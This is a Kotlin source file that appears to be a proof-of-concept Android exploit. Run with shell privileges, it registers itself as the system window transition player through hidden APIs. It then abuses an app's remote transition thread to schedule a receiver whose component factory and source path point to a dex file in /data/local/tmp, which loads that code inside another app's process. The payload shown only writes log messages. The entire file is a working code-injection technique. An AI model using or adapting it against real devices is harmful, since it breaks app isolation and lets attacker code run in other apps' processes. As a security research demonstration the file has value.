@file:JvmName("_")

import android.app.AppComponentFactory
import android.app.IActivityTaskManager
import android.content.BroadcastReceiver
import android.content.ComponentName
import android.content.Context
import android.content.Intent
import android.content.Intent.ACTION_BOOT_COMPLETED
import android.content.pm.IPackageManager
import android.content.pm.ResolveInfo
import android.os.IBinder
import android.os.Looper
import android.os.Process
import android.os.ServiceManager
import android.util.Log
import android.view.SurfaceControl
import android.window.ITransitionPlayer
import android.window.TransitionInfo
import android.window.TransitionRequestInfo
import kotlin.concurrent.thread


@JvmName("main")
fun start(args: Array<String>) {
    Looper.prepareMainLooper()
    val woc = IActivityTaskManager.Stub.asInterface(ServiceManager.getService("activity_task")).windowOrganizerController
    woc.registerTransitionPlayer(object : ITransitionPlayer.Stub() {
        override fun onTransitionReady(transitionToken: IBinder, info: TransitionInfo, t: SurfaceControl.Transaction, finishT: SurfaceControl.Transaction) {
            t.apply()
            finishT.apply()
            woc.finishTransition(transitionToken, null)
        }

        override fun requestStartTransition(transitionToken: IBinder, request: TransitionRequestInfo) {
            thread {
                request.remoteTransition?.appThread?.let { remote ->
                    val intent = Intent(ACTION_BOOT_COMPLETED)
                    val receiverInfo = (IPackageManager.Stub.asInterface(ServiceManager.getService("package")).queryIntentReceivers(intent, null, 0, 0).list.first() as ResolveInfo).activityInfo.apply {
                        applicationInfo.appComponentFactory = ComponentFactory::class.qualifiedName
                        applicationInfo.sourceDir = "/data/local/tmp/_.dex"
                    }
                    intent.component = ComponentName.unflattenFromString("a/b")
                    remote.scheduleReceiver(intent, receiverInfo, null, 0, "", null, false, true, 0, 0, 0, "")
                }
            }
            woc.startTransition(transitionToken, null)
        }
    })
    Looper.loop()
}

class ComponentFactory : AppComponentFactory() {
    init {
        Log.e("natsuki", "pid:${Process.myPid()}, processName:${Process.myProcessName()}")
    }

    override fun instantiateReceiver(cl: ClassLoader, className: String, intent: Intent?) = object : BroadcastReceiver() {
        override fun onReceive(context: Context?, intent: Intent?) {
            Log.d("natsuki", "In fact, We're Winning So Much")
        }
    }
}
